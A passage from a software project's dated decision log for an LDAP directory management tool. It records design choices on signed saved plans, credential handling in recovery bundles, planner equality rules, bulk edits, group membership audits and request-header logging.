  legitimately differ, while a plan's host and bind are what its author
  connected with, and planning the input again is the honest way to use it
  elsewhere.
- **Read as strictly as the command line reads it.** Unknown fields, a
  baseline, a modification or deletion without its expectation, a rename,
  a password change or a withheld value refuse the whole file.
- **Staged, not applied.** "Review plan" stages the changes exactly as
  written and the ordinary checked plan runs at once, as for a recovery
  bundle. A change whose entry moved since it was saved shows as a conflict.
- **Whole or not at all.** While the changeset is exactly the loaded plan,
  its heading says so and Apply is refused unless every change would apply,
  as `alder apply --plan` refuses it (exit 4); the ordinary changeset would
  have applied the part that still holds. An adds-only plan, which carries
  no expectation, goes through that check too, and the session is checked
  again before Apply, because the changeset outlives a reconnect to another
  server. A run that stops part way leaves an ordinary changeset. Removing
  or adding a change makes
  the rest an ordinary changeset, as editing a staged project plan does: an
  edit is a new review, and every change still carries its expectation.
- **One API addition: the session names its configuration identity.**
  The file is read in the browser and its changes go through `POST /plan`
  and `POST /changeset/apply`, which already hold changes with expectations
  to a checked plan. Since #243 a saved plan records `configBindDn`, the
  configuration identity it was made with, and `alder apply --plan` refuses
  another one. To refuse it here too, `GET /session` now returns
  `configBindDn` when the session has one (its password never). A plan with
  one is refused in a session without it, and the reverse, compared without
  regard to case as the command line compares it. The decision to keep the
  basket unlocked was confirmed on 2026-10-16.

### 2026-10-16 — a rebase says the DNs it leaves inside values

An environment's suffix moved every entry name and every DN-syntax value,
and named a value of another syntax only when the whole of it read as a DN
below the project's suffix. A DN inside a value -- `memberURL:
ldap:///ou=people,…??sub?(uid=*)`, a `labeledURI`, an `aci` with
`groupdn="ldap:///cn=admins,…"` -- was left as written and not said, so the
plan reported nothing while, on a directory shared by both environments, the
development group and ACI went on naming production's entries. What was
settled:

- **Said, not rewritten.** Such a value is listed in `leftAsWritten` with
  the reason `contains_dn`, on standard error and in the JSON. Rewriting
  text inside a URL or an ACI means parsing formats the schema does not
  describe, and a wrong guess would change what a reviewed ACI grants; the
  rebase rewrites only what the schema says is a name.
- **Found by the suffix where a DN ends.** The suffix is looked for after a
  comma, a slash (`ldap:///`, `ldaps://`, `ldap://host:389/`), a quote,
  `=`, `(`, a line break or at the start of the value, not followed by more
  of a value or another RDN (`dc=testing`, `dc=test.example`, `…,dc=com` do
  not match), ignoring ASCII case and spaces around commas and `=`. A value
  that is not UTF-8 is read too, since folding is ASCII. Percent-encoded
  URLs, escaped commas and types written as OIDs are not recognised. One pass
  to fold the value and one comparison for each place the suffix appears:
  linear in the value for a suffix of usual length, value times suffix at
  worst. The rebase runs on the command line only, on the user's own files.
- **A DN-syntax value that is no DN is said too** (`not_a_dn`). It was sent
  as written, for the directory to judge, and that stays; it was silent.
- **`reason` is added to each `leftAsWritten` object**: `reads_as_dn`,
  `contains_dn` or `not_a_dn`. One per entry, attribute and reason. A saved
  plan records only the rebase's `from` and `to`, so its format does not
  change, and neither does the plan or the exit status.

### 2026-10-16 — saved plans: bound to the project, read before shown, keys exact

An audit of saved plans (#236, #243) found four gaps, fixed together:

- **The changes were bound to nothing.** The digest bound a project's
  files, and apply never asked whether the saved changes came from them; the
  reader took a modification expecting nothing (`"attributes": []`, which
  always holds). Editing the file alone -- a member added to a group outside
  every managed base -- applied. Now every modification must expect each
  attribute it changes (the reader refuses an empty expectation; once
  connected, names are compared through the schema, as the expectation was
  written), and `project apply --plan` renders the project for the
  environment, suffix included, and refuses (3, `saved_plan_mismatch`) any
  change its desired state would not make: an entry the files do not
  describe, an add that is not the files' entry exactly, or a modification
  that is not a `replace` of an attribute the files name with the values
  they give. That is all the desired-state planner emits, so a real plan
  passes. A change set's saved plan has no source to bind to; the docs now
  say the file is the whole input, and point at signing.
- **The expectation was read after the plan was shown**, and never compared
  with it, so an edit in between went into `expect` and was overwritten
  unseen. Reading every entry before planning would cost a read per entry
  the project describes; instead the saved changes' plan, already made to
  prove the file applies, must match the shown plan item by item -- action,
  membership effect, references -- or the file is not written (4). Those are
  everything a plan says about the state it found; the rest of an item is
  the record, the same in both. Both `--out` paths share this code.
- **The reader matched keys in any case and took the last of two.** A token
  walk now refuses a duplicate key in any object and any key that is not the
  struct's own spelling, before decoding.
- **`project apply --plan` without a terminal or `--yes`** said 5 for a file
  made for another environment, where the docs say 3. The file is now read
  and matched first, as `alder apply --plan` already did.

A review of those fixes tightened the binding to what the planner does:
a replacement of an attribute the directory keeps (operational or
`NO-USER-MODIFICATION`, as `plan.Reconcile` skips them; an add keeps them,
as the planner adds the record whole) is refused, for which the schema
summary gains `noUserModification`; an entry is matched by its name as the
plan writes it, not as `dn.Equal` folds it, since a naming attribute may be
case-exact; a replacement of an attribute the files write under two names on
one entry is refused, because reconcile replaces each name in turn and the
result depends on their order; and references are compared as none where an
item has none and both searches ran to the end. Binding guarantees nothing
is written that the files do not say. It does not stop a file from leaving
changes out; signing is what proves a file is the one reviewed.

### 2026-10-16 — recovery: credentials found by value, and definitions are not settings

Two ways a configuration step was marked `exact` when it should not have been.

- **Four secrets were missing from the sensitive table**: `olcDbIDAssertBind`
  and `olcDbACLBind` (back-ldap, back-meta, asyncmeta; both carry
  `credentials=`), `olcDbACLPasswd`, and 389 DS's
  `nsDS5ReplicaBootstrapCredentials`. A recovery bundle copied the old
  password into the compensation and the new one into the expectation. They
  are added to `sensitiveAttrs` and to `neverReleased` -- each is the
  password in the clear, never a digest -- and to the per-server sets in
  `internal/config`. Recovery now also asks the configuration reader's own
  name rule (`config.NameLooksSensitive`: "secret", "rootpw", a "-pw" or
  "passwd" ending, and so on), so a setting a configuration read withholds,
  such as `olcDbPseudoRootPW`, is never captured into a bundle either. No OID
  was added: none was checked against a published source.
- **A table alone is the shape of this bug**, which is the third time it has
  happened (`olcSyncrepl`, then these). So the configuration branch of
  recovery also refuses any attribute whose value -- as written, or as the
  server held it before or after -- matches `(?i)\bcredentials=`, with the
  same `sensitive_value_not_captured`. The next back end's bind setting is
  caught by what its value says, not by someone remembering to list it. Kept
  to recovery: the entry view and exports still go by name, because
  withholding by value there would hide a value the operator reads to know
  what is set, and the table is where that is decided.
- **A definition is not a setting.** Schema targets are found once, at
  connect, by a one-level search, so `cn=schema,cn=config` itself and a
  collection created later are classed as configuration, and a definition
  written there was compensated by putting the whole attribute back -- a
  `delete olcAttributeTypes` that removes every definition the entry holds.
  The configuration branch now refuses the definition attributes by name
  (`olcObjectIdentifier` among them), as
  it refuses access rules, with `schema_or_config_not_supported`. Routing
  them to the schema branch instead was rejected for now: it would mean
  classing targets by DN shape (`cn=schema,<configContext>`), which
  `targetKind` deliberately does not do, or re-reading the targets per plan.
  Refusing is the smaller change, and it is never wrong.

### 2026-10-16 — a saved plan can be signed, and an apply can require it

The last later item of the saved-plans proposal: a signed plan, wrapped
with `alder sign` as any document is. `alder apply --plan` and `alder
project apply --plan` read an `alder-signed` envelope whose payload is an
`alder-plan`; the payload goes through the plan's own strict reader, and
the envelope's keys are read exactly too.

- **`--trusted-keys` on an apply refuses an unsigned plan (3).** This is
  stricter than `alder serve --trusted-keys`, which reads unsigned
  documents unless `--require-signature`. A server reads documents to show
  them, and most are unsigned; an apply writes, and naming the keys on it
  is asking for the plan's origin to be established. A second flag
  (`--require-signature` on apply) would make the safe reading the one
  that takes more typing. A valid signature by another key is refused (3)
  too.
- **Without `--trusted-keys`, nothing changes** (owner's decision, for 1.x
  compatibility): an unsigned plan applies as before, and a signed one is
  unwrapped and applied with its signature reported as not checked. An
  envelope names its keys by id only, so with no key named nothing can be
  verified; only a malformed signature or an unknown algorithm is refused
  then (8). A mismatch against a named key is always 8.
- **Checked before connecting** and before any confirmation, with the
  other exit-3 refusals of the file, so a refused plan opens no session.
  Every check of a bare plan still runs on a signed one.
- **Shown.** The plan's header names each signer, key id and whether it is
  trusted; `--json` adds `signature`, shaped like `alder verify --json`.
  `--trusted-keys` is never read from `ALDER_*`.
- **The browser refuses a signed plan** with the command that checks it.
  It holds no trusted keys, and unwrapping one unchecked would let a
  signature that was relied on go unverified.

### 2026-10-16 — reading a project is bounded by its size

POST /project/plan reads a project from the request, so what its files can
make the reader do has to grow with them, not with their square. An audit
found three ways it did not: an entry written N times was a problem for every
pair of copies (3,000 copies, 168 KB, answered with 561 MB); a pattern written
P times over F files was P×F problems; and N distinct entries under one parent
were compared pairwise, an hour of CPU in 16 MiB.

- **Entries are found by `dn.Key`**, a string two DNs share exactly when
  `dn.Equal` says they are equal (types and values case-folded as
  `strings.EqualFold` folds them, values space-folded, a multi-valued RDN's
  assertions sorted, a hexstring kept apart), so a duplicate is one map
  lookup, and is reported once, against its first description. The unmanaged
  report and the overlap check between managed bases use the same key.
- **A pattern repeated in a subtree is read once**, a file two of its
  patterns match is listed once, and a file two subtrees claim is reported
  once. A project lists at most 1,000 distinct patterns: each is a directory
  read and matched in full, so patterns times files is the work.
- **At most 100 problems are listed**, then one saying how many more; the
  error still counts them all.
- **A project over 2,000 entries is refused as it is read**, before any
  record is compared: one plan covers no more, so it could never be planned.
  The server answers it in POST /plan's words for the same document; the
  client says so and exits 8, where it used to validate and then be refused.
  Problems the files and alder.yaml already showed are listed with it, not
  hidden behind it. `project fmt` makes no plan and reads any size.
- **A wildcard pattern holds at most 256 bytes, and a path a request carries
  4,096, with no name in it over 255** (PATH_MAX and NAME_MAX). `path.Match`
  costs a pattern's length times a name's: one 120 KB pattern and name took
  8 s. NewFS lists a file's directories by slicing its path and stops at the
  first already listed, so a deep path is linear too.

### 2026-10-22 — a plan asks whether a value is held under its equality rule

A modification's `add` and `delete` were compared with the entry byte for byte
(`satisfied`). Two wrong answers followed, both on the attributes people edit
most. An add of `Platform` to an entry holding `platform` in a
`caseIgnoreMatch` attribute planned as `modify`; the directory then refused it
as `attributeOrValueExists`, and a changeset stopped at that entry. A delete of
`Platform` from the same entry planned as `unchanged` -- the plan said nothing
would happen, and the directory would have removed `platform`. The first is a
nuisance; the second is the plan lying, which the function's own comment says
it must never do. Open question 1 of `docs/proposals/bulk-attribute-edit.md`,
accepted to ship before the bulk edit, which is where a byte comparison stops
a run halfway.

- **Four rules, and only four.** `distinguishedNameMatch`, `caseIgnoreMatch`,
  `caseIgnoreIA5Match` and `caseIgnoreListMatch`, by name or OID, resolved
  through `SUP` as the schema browser resolves them. Keys are
  `snapshot.KeyerForRule`'s, so a drift comparison and a plan agree on what
  "the same value" is.
- **Anything else is bytes, never a guess**: another rule Alder knows
  (`caseExactMatch`, `integerMatch` and the rest stay out of this change), a
  rule it does not, an attribute the schema does not define, and no schema.
  An unknown rule keeps the old answers in both directions, the delete case
  included; that is the cost of not guessing, and the directory is still the
  authority at apply.
- **A replacement is not changed.** It is satisfied only when the bytes already
  match, because replacing `platform` with `Platform` is a correction the
  directory accepts and somebody meant. Desired state's reconcile (`SameValues`)
  is byte-exact for the same reason, and unchanged.
- **Not narrowed.** An add naming two values of which one is held is still one
  `modify`, which the directory refuses whole; the planner reports and does not
  rewrite what it was given. The bulk edit composes one value per entry, where
  this does not arise.

A conformance case on both servers holds the planner to the directory, not to
RFC 4517: for one pair per rule (`description`, `mail`, `seeAlso`, the last
with a name spelled in capitals and with spaces), the add the planner calls
`unchanged` is refused by the server as `attributeOrValueExists`, and the
delete it calls `modify` removes the stored value.

### 2026-10-22 — bulk attribute edit, as built

`docs/proposals/bulk-attribute-edit.md`, Option A, with every open question
answered as recommended and membership values from the entry picker only. The
browser composes one `ChangeRequest` per selected DN (`web/src/lib/bulk-edit.ts`)
and stages them through `stageChanges`; there is no API change. It stays on the
allowed side of the excluded bulk provisioning for the four reasons the
proposal gives: the DNs are ones the directory returned, every record is a
`modify`, the value is the operator's and the same for every entry, and the
set is fixed when it is staged.

- **An add and a removal carry one value.** The proposal's table says "values".
  The plan-equality decision above records why one is right: an add of two
  values of which an entry holds one is refused by the directory whole, and the
  planner reports it rather than rewriting it. With one value per record the
  plan's `unchanged` is exact, and a second value is a second edit. A
  replacement takes the whole list, which is what it means.
- **Offered attributes come from the rows' own `objectClass`**, one
  `GET /schema/requirements` per distinct set of classes, at most 20 sets.
  Never offered: a sensitive, operational, `NO-USER-MODIFICATION`, obsolete,
  undefined or `elsewhere` attribute, a password, binary, certificate or image
  value, `objectClass`, `memberUid` and `memberURL`. `member` and
  `uniqueMember` take add or remove, one picked entry.
- **The naming exclusion reads the leftmost RDN's types in the browser.** The
  server is still the authority on the DN; a type this misses is refused by the
  directory at apply as `notAllowedOnRDN`, as it was before.
- **The configuration tree and the schema entry are refused as a selection**,
  from the locations the session announces (`config.dn`, `subschemaSubentry`),
  as `configPlace` decides elsewhere.
- **The heading** ("One modification over N entries: …") is set only when the
  changeset was empty, and dropped on any other change to the basket, as a
  project's is.

### 2026-10-22 — saved searches: accepted

`docs/proposals/saved-searches.md` was reviewed and accepted: Option B, one
search per `*.search.yaml` file anywhere below `alder.yaml` outside
dot-directories, found by its suffix, and every open question answered as
recommended, with one change.

- **No `POST /search/file`.** *Save as file* renders the YAML in the browser
  from the search's URL parameters, and `alder project validate` is the
  check of what was written. One reader of the format, and no endpoint that
  exists to render a file the reader then checks again.
- **`alder.yaml` is unchanged**, so an older release plans and applies a
  project holding search files exactly as before: it never reads them.
- **The project format gains a second file kind.** A saved search is not
  intended state; PROJECT.md says so rather than leaving it implied. A
  search file never changes the digest a saved plan binds.
- **The browser sends `*.search.yaml`** beside `alder.yaml` and `*.ldif`
  (amending the 2026-10-13 rule), and `POST /project/plan` returns the
  searches beside the plan.
- **The client links `internal/filter`** to validate offline. It has no LDAP
  code, and the dependency test's list of allowed server packages grows by
  one.
- **Never in browser storage.** The file is the source of truth; the URL is
  the per-browser form.
- **Settled questions:** discovery by suffix, not a list in `alder.yaml`; a
  project still needs a managed subtree; the search page takes `attrs` and
  `cols` from any link; `--json` is one array; `GET /export/ldif` gains
  `attributes` and the Ansible export does not.

### 2026-10-22 — bulk attribute edit: accepted

`docs/proposals/bulk-attribute-edit.md` was reviewed and accepted: Option A,
the browser composes one `modify` per selected entry and stages them through
the existing changeset, with every open question answered as recommended.
No API change.

- **Why it is not bulk provisioning**, restated so the excluded line is never
  read by count: the targets are DNs the directory returned and the person
  selected; nothing is created, and an entry gone by the plan is a conflict,
  never an add; the modification is authored once, with no per-row value;
  the set of DNs is fixed when it is staged, and no filter is run again at
  apply.
- **Membership attributes: add and remove only, the value from the entry
  picker only.** A member added is an entry the directory returned. Neither
  `memberUid` nor `memberURL` can be picked, so neither is offered.
- **The planner's equality fix ships first**, as its own change.
- **Attributes permitted by every selected entry** are offered, with a toggle
  to widen; the changeset gains a heading for a single bulk edit, dropped on
  any other change to the basket.

### 2026-10-22 — group membership tools: accepted with changes

`docs/proposals/group-membership-tools.md` was reviewed. Part 1 is accepted
as proposed, one record per group. Part 2 is accepted with four additions,
now written into the proposal, and counts as accepted only when it is built
with them.

- **Part 1 keeps the single-value actions** as the fallback when a busy
  group's one record goes `plan_stale`.
- **`GET /members`'s `dangling` holds only *no such object*** (open question
  1); any other failed read is an error on the walk. Ships first, on its
  own.
- **Part 2, the additions.** What is read is narrowed to what the groups
  name: few names are read directly, and otherwise the deepest common
  ancestors of their parents are searched, with the 50,000 ceiling on what
  is actually read. The audit is refused whole on `sizeLimitExceeded`,
  `timeLimitExceeded`, `adminLimitExceeded` or a search reported truncated,
  because the driver maps `sizeLimitExceeded` to truncation and an existence
  read that stopped early would turn every later name into "not found". A
  DN at or below a referral is "not checked", never "not found", and
  referrals are not chased. The staging confirmation repeats *not found by
  `<bind>`; an entry this bind may not see is removed the same way*.
- **The wording is a rule:** no screen calls a value the audit did not find
  "deleted".

### 2026-10-22 — the later features of the same batch

Decided at the same review, before any of them is proposed:

- **No password policy check.** 1.21 settled that Alder reports the policy
  and the state and decides nothing, and the server-side quality modules
  (OpenLDAP's `pwdCheckModule`, 389 DS's dictionary check) cannot be
  evaluated locally. A check that said "accepted" while one of them would
  refuse would be the confident wrong answer 1.21 exists to avoid.
- **Replication health gives its verdict in time only.** A change sequence
  number says when, per origin, not how many; "behind by N changes" would
  need a changelog Alder does not read.
- **The index advisor reads a log the operator uploads or pipes in, and
  nothing else.** No accesslog read over LDAP: that would be Alder fetching a
  log. Separately, the charter's configuration-tree list is to record the
  index path 1.32 built, since the code already does it.
- **Entry templates are shelved** unless a shape appears that does not
  template: the 2026-09-05 decision that creation is generated stands.

### 2026-10-22 — a member is dangling only when the directory says there is no such entry

`GET /members` listed as `dangling` every member whose read failed: a refusal,
a timeout and a lost connection beside the answer "no such object". The first
of those says the bind may not read the entry, the others say nothing about it
at all, and the list was documented as the directory's own answer -- deleted,
or not visible to this bind, which a server deliberately does not tell apart.
Open question 1 of `docs/proposals/group-membership-tools.md`, accepted to ship
before the membership audit reuses the wording.

- **`dangling` is "no such object", and only that.** The driver's own test
  (`ldapdriver.Error.IsNoSuchObject`), the one `isNoSuchObject` already applies
  for the plan and the outcome check.
- **Anything else is `errors`**, a new optional list: the member, a sentence in
  the words a failed request gets elsewhere, and the result code when the
  directory sent one (none for a timeout or a lost connection). Such a member is
  neither counted nor followed, as before.
- **A walk whose request has ended stops**, marked truncated, rather than
  recording every remaining member as the same error.
- **FEATURES.md no longer says "a member DN whose entry was deleted"**, which
  is the wording the API has said since 2026-09-07 it must not use.

A conformance case on both servers: a group naming one entry that exists and
two that never did, one under a parent that is not there either, lists both as
dangling and reports no errors. A refused or timed-out read cannot be produced
on demand from either harness server, so those are held by unit tests against
a reader that returns them.

### 2026-10-23 — `uniqueMember` is compared under `uniqueMemberMatch` too

The planner's add and delete compared four rules under the attribute's
equality rule and everything else as bytes (2026-10-22, above). `uniqueMember`
was in the second group, and it is the membership attribute of every
`groupOfUniqueNames`: adding `UID=Bob,…` to a group holding `uid=bob,…` planned
as a change the directory then refused, which stops a changeset or a bulk edit
at that entry, and deleting it planned as nothing to do while the directory
would remove the member. The group tools add and remove these values, so the
second case is the one that lies.

- **A fifth rule, `uniqueMemberMatch`**, by name or OID, keyed by
  `snapshot.KeyerForRule` as drift already is: the name compared as
  `distinguishedNameMatch` compares it, then the optional `#'…'B` UID exactly
  as written.
- **The UID is never folded.** RFC 4517 makes a bare name and the name with a
  UID two values, and a server may still differ on the edges (a missing UID
  in an assertion, how a bit string is normalised). Keeping the UID as written
  means the planner only ever calls two values the same when the names match
  and the UIDs are character for character equal, which no server can read as
  different. Every other pair is planned as before, bytes' answer in both
  directions.

A conformance case on both servers holds the two "same value" pairs (a bare
name, and a name with a UID, each spelled in other case and spacing) to each
server as the 2026-10-22 case does: the add is refused as
`attributeOrValueExists` and the delete removes the stored value. The pairs it
calls different are checked against the planner and only logged against the
server, since the planner does not depend on that answer.

### 2026-10-22 — saved searches, as built

Saved searches as accepted (`docs/proposals/saved-searches.md`): one
`NAME.search.yaml` per search below `alder.yaml`, read by `internal/project`,
listed and run by `alder project search`, returned beside a project's plan by
`POST /project/plan`, and opened in the browser as a link. No
`POST /search/file`. What building it settled that the proposal left open:

- **The suffix is matched exactly**, in the client, the server and the
  browser. `.ldif` is matched without regard to case in the browser; a
  search file is not, because the server's reader is the one that decides,
  and a file one checkout sees and another does not is worse than a file
  ignored on both.
- **With neither `attributes` nor `columns`, a search asks for every user
  attribute**, as a search naming none does, and the table keeps choosing its
  own columns. The web page then asks for its own six, as it always has; the
  file says nothing it does not mean.
- **The heading over an opened search is held in memory, not the URL.** The
  URL carries the search (`attrs` and `cols` join base, scope, filter and
  limit), and a link anyone can write must not be able to say "from
  directory/". The heading comes down once any part of the search differs
  from the file's.
- **"Nothing matched" exits 0.** The export answers an empty match with 400,
  because an empty file is not an export. `project search` asks `POST
  /search` for one entry when it gets that answer, and only an empty answer
  there is "matched nothing"; anything else is the directory's refusal (8).
- **`--json` is one request.** `POST /search` pages the directory itself up
  to the search's limit, at most 10,000 entries, so the client's array is that
  response's `entries`, and a truncation is said on standard error.
- **`GET /export/ldif` gains `attributes`**, the one API change a saved
  search needs to export what it asks for. Naming a secret there does not
  include it: the writer still withholds it unless `includeSensitive` is set.
- **The client links `internal/filter`**, through `internal/project`, to
  check a filter offline. It holds no LDAP code; the dependency test that
  forbids go-ldap, the driver and the API server still passes.

Conformance on both servers holds a search's link (`POST /search` with the
file's values) and `alder project search` to the same entries, its LDIF to
`GET /export/ldif`'s byte for byte, and an environment's suffix to moving the
base. A journey opens examples/project's `people/engineers` from the Import
screen and checks its rows against `ldapsearch` in each server's container.

### 2026-10-22 — the charter names the index path 1.32 built

Section 2 of the charter lists what Alder writes in the configuration tree
beyond the schema -- the settings a comparison has proved, OpenLDAP overlays
whose module is loaded, 389 DS plugins on or off -- and ends "Nothing else".
Since 1.32 ("indexes get a door") `POST /config/indexes/candidate` has also
derived the change that adds an index on one attribute, with no comparison
behind it: a value on the database entry for OpenLDAP, an entry of its own
under the backend for 389 DS. The 1.32 entry did not touch the charter, so the
list has described less than the code does for a month.

The line is corrected, not widened, as with the 2026-09-06 and 2026-10-13
corrections: it now names adding an index on one attribute of a database that
serves a naming context. Nothing in the code changes. Indexes are still added
only through the derived candidate, planned and reviewed like any change;
removing or rewriting one stays where 1.32 left it, refused with
`index_value_shared` or as an index the server maintains for itself.
Recorded now because the index advisor, when it is proposed, stages its
changes through this path, and it should rest on a line the charter states
rather than on one it contradicts.

### 2026-10-22 — many members at once, as built

Part 1 of `docs/proposals/group-membership-tools.md`, Option B, with the
single-value actions kept as the fallback for a busy group. No API change: the
browser composes the record (`web/src/lib/group-members.ts`) and it is planned,
reviewed and applied through the ordinary change dialog.

- **One record per group, only values that change anything.** The group is
  read when the dialog opens; an add carries the picked DNs it does not hold,
  a removal the ones it does, each as the group stores it. The browser's
  comparison folds case and spaces and orders a multi-valued RDN; it errs
  towards "different", and the plan compares again under
  `distinguishedNameMatch`. At most 1,000 values.
- **Only `member` and `uniqueMember`.** `memberUid` and `memberURL` cannot
  come from a search, and keep their single-value actions.
- **Members come from searches**, several ticked in one picker. There is no
  box to paste DNs into.
- **Nesting.** A picked group whose expansion (`GET /members`, 2,000) reaches
  the target is refused with the chain; one whose expansion stopped early is
  refused as unchecked. A person the group already reaches through another
  group is told so, and still allowed.
- **Stale is the price, and it is said.** The baseline binds the attribute, so
  any member change by somebody else refuses the record as `plan_stale` with
  nothing written. The refusal, in the change dialog and the changeset, says
  so and names *Add member* and *Remove*, which change one value and still
  apply.

### 2026-10-22 — members nobody can find, as built

Part 2 of `docs/proposals/group-membership-tools.md`, with the four additions
of its acceptance. One new read-only endpoint, `POST /members/audit`, and one
new error code, `audit_incomplete`.

- **"Not found by this bind" is a rule.** Every screen that reports a value
  the audit did not find names the identity that did not find it, and none says
  "deleted": a server answers *no such object* for a deleted entry and for one
  the bind may not see alike. The staging confirmation repeats it, with the
  bind spelled out, above its button.
- **Reads narrowed to what the groups name.** At most 200 distinct DNs are
  read one by one as base searches for no attributes; more are checked by a
  names-only, paged search under their parents, a parent below another dropped,
  and the deepest lifted while more than 50 bases remain, never above their
  naming context. One level down where every name is a child of the base, a
  subtree otherwise. The 50,000 ceiling is on what is read, summed over every
  search, and answers as a data capture's does.
- **Whole or refused.** `sizeLimitExceeded`, `timeLimitExceeded`,
  `adminLimitExceeded`, a truncated result (the driver's report of a size limit
  on an unpaged search) and more groups than the limit each refuse the audit
  with `audit_incomplete`, naming the search and the limit. The harness cannot
  return a limit on demand without configuring one for the bind, so those cases
  run against a driver double, one each; the rest are conformance cases.
- **Referrals are reported, never followed.** A value at or below a referral
  -- a search result reference, or a referral result on a direct read, whose
  URLs and matched DN the driver now keeps (`ldapdriver.Error.Referrals`,
  `ReferralDN`) -- is *not checked*, with `below_referral`. A URL naming no DN
  makes everything under that search's base not checked. Because a server
  need not answer a read *below* a referral object with a referral -- 389 DS
  answers *no such object* -- the audit first searches each naming context the
  names are in for `(objectClass=referral)`, names only, where the schema
  defines the class, and reads nothing below a reference it returns.
- **The clean-up.** Nothing is chosen to begin with; the choice is read again
  by `GET /entry` before staging (a 404 is still not found; anything else
  leaves the value in place and says so) and staged as one `delete` per group
  and attribute through `stageChanges`. A group the removal would empty is left
  out when its classes require a member, with the reason; one whose classes do
  not is emptied, and the confirmation says so. Read-only shows the report and
  no clean-up.

### 2026-10-30 — the name is a trademark, and the CLA can follow Alder

The owner asked for the safest licensing position that needs neither a
company nor money yet.

- **The AGPL stays.** It already keeps the code from being taken closed.
- **CLA 1.1** lets the Maintainer transfer the agreement, and the licences in
  it, to whoever takes over Alder: a company set up later, or a buyer. Without
  it, every contributor would have to sign again before a transfer. Nobody had
  signed 1.0 (`signatures/v1.json` is empty), so nobody is affected, and the
  signature file is kept.
- **TRADEMARKS.md** says the name and logo are the Maintainer's and are not
  licensed by the AGPL (its section 7(e)): an unmodified Alder keeps the name,
  a modified one or a fork takes another, and a hosted service under the name
  needs permission. The marks are unregistered for now; registering one
  (EUIPO or a national office) is the step that costs money, and is left for
  later.
- **Not done, on purpose:** a source-available licence (BUSL, FSL) for future
  releases. It would stop a hosted competitor, but at the cost of being open
  source. The CLA keeps it possible if one appears.

### 2026-10-30 — logging a request header, as built

The owner accepted [proposals/request-header-logging.md](proposals/request-header-logging.md)
with every open question as recommended: one header, the fixed attribute
`request_header`, the refusal list as proposed, every line written while
answering a request.

- **`internal/reqlog`** holds it: the cleaning (printable ASCII, 128 bytes),
  the name check, a Fiber middleware that stores the value in the request's
  `UserContext`, and an `slog.Handler` wrapper that adds the attribute when a
  record's context carries one. The wrapper is always installed; without the
  flag no context carries a value and nothing changes.
- **The call sites take the request's context**, by moving to the
  `...Context` logging calls: the API handlers' refusals and applies, the
  driver's `change applied`, `change rejected` and reconnect lines (which
  already had the request's context), and `session opened`, for which
  `Store.AddReplacing` and `Store.AttachReference` now take a context.
  `session closed` is written by the reaper or a close, with no request
  behind it, and carries nothing.
- **A line break in the value never reaches the log**: the HTTP layer turns
  it into a space before Alder sees it, and the cleaning would drop it
  otherwise. A test sends one.
- **The name check runs before anything listens.** `Authorization`,
  `Proxy-Authorization`, `Cookie`, `Set-Cookie`, any name containing
  `token`, `secret`, `password` or `key`, and anything that is not an HTTP
  field name, are refused with the flag named.

### 2026-10-30 — several signers on a saved plan

The owner asked for it ("build S2"): `--min-signers N` on `alder apply
--plan` and `alder project apply --plan`, a two-person rule in plain CI. Two
reviewers sign the saved plan, each with their own key (`alder sign` already
adds a signature to a signed file), and the apply job refuses fewer.

- **It extends `--trusted-keys` and nothing else.** It counts valid
  signatures by distinct keys `--trusted-keys` names. A key nobody named was
  never checked, so it never counts; one key's signature counts once,
  however often an edited file carries it.
- **Refused before connecting**, with the other signature refusals: exit 3,
  `signatures_too_few`, the same code family as `signature_untrusted`. The
  plan shown, and `--json`'s `signature`, already list every signer.
- **A usage error (7)** without `--trusted-keys`, when negative, above the
  envelope's limit of 8 signatures, or above the number of keys named: none
  of those could ever be met, and saying so beats refusing every plan.
- **Command line only**, like `--plan` and `--trusted-keys`: an environment
  variable that lowers it would be a way round the rule nobody sees.
- **Not on `alder serve`.** The server reads signed documents to show them;
  it does not apply saved plans, so there is nothing to count there.

### 2026-10-30 — two configuration undos that were not exact

Two gaps the 16 October recovery audit left open, both steps a bundle called
`exact` when they were not.

- **A setting the bind cannot read.** A configuration bind may be allowed to
  write a setting it may not read. The entry was read before and after the
  change, found no value either side, and the step was `exact` with nothing to
  undo: whatever the server held before was lost without a word. Checked on
  389 DS with a bind that has `write` and no `read` on one attribute. A
  setting read empty before *and* after a change that succeeded is now
  reported with `hidden_attributes_unknown` and not compensated, as access
  rules already were. Empty on one side only is still read as unset there:
  the same bind read a value on the other, so it can read the attribute. A
  plan cannot know what the bind may read, so its assessment still says
  `exact`; the bundle made at apply is what says otherwise.
- **A setting applied only at start.** 389 DS stores a new
  `nsslapd-maxdescriptors` at once and runs with the old one until it is
  restarted, and the undo does the same. The step was `exact`. It is now
  `partial` with a new reason, `restart_required`, and the compensation is
  still written: the stored value is what the next start reads. Which
  settings those are comes from the server, as the configuration editor
  already reads it (`nsslapd-requiresrestart` on `cn=config`, matched by
  attribute name, the cautious reading), through a new
  `config.RestartRequired` that reads the root entry alone, once per plan or
  apply, and only when a change lands in the configuration tree. A server
  that publishes no such list -- OpenLDAP -- has no step marked this way.
- **Format.** `restart_required` is the fifth reason code added to version 1,
  the same way as the four in 1.38: an older release refuses a bundle that
  carries it rather than half-reading it.

### 2026-10-30 — replication health, as built

`docs/proposals/replication-health.md`, accepted with every open question as
recommended ("go ahead"). Feature 5 of the 2026-10-21 batch.

- **Compared on the change sequence, not the raw value.** A 389 DS vector
  value carries two CSNs, and the first is where that server started with
  the origin: two replicas holding exactly the same changes write different
  values. `Cursor.CSN` is the last one on 389 DS and the whole value on
  OpenLDAP, and two cursors from one origin are ordered by it as text, which
  both forms allow (fixed width, the time first). That also orders two
  changes in the same 389 DS second, whose span is zero.
- **The span is the origin's clock against itself.** It is the difference
  between the two stamps, both made by the origin; the reader's clock enters
  only the age shown beside "in step".
- **The generation is read now** (`Suffix.Generation`, from the
  `{replicageneration}` line `parseRUV` skipped), and two different ones are
  `not_comparable`.
- **An unread part of a report that names no compared suffix makes the
  whole answer incomplete**, since the suffix it belonged to may be missing
  from that report altogether.
- **The command line compares files.** `alder replication` writes an
  `alder-replication` document with the server and when it was read;
  `alder replication compare` reads two and contacts nothing, so the CLI keeps
  one connection per command. Reports read more than a minute apart are said
  to be. Exit codes follow `alder diff`; `--tolerate` defaults to exact.
- **The card asks the API**, `GET /replication/compare`, with the reference's
  report, so the interface and the command line share one comparison.

### 2026-10-30 — the index advisor, as built

`docs/proposals/index-advisor.md`, accepted with every open question as
recommended. Feature 6 of the 2026-10-21 batch.

- **`internal/indexadvice` reads a stream.** Lines are recognised by what
  they contain (`conn=N op=M SRCH base=`, `RESULT`, `SEARCH RESULT`, the
  `_candidates: (attr) not indexed` lines), so whatever syslog or journald
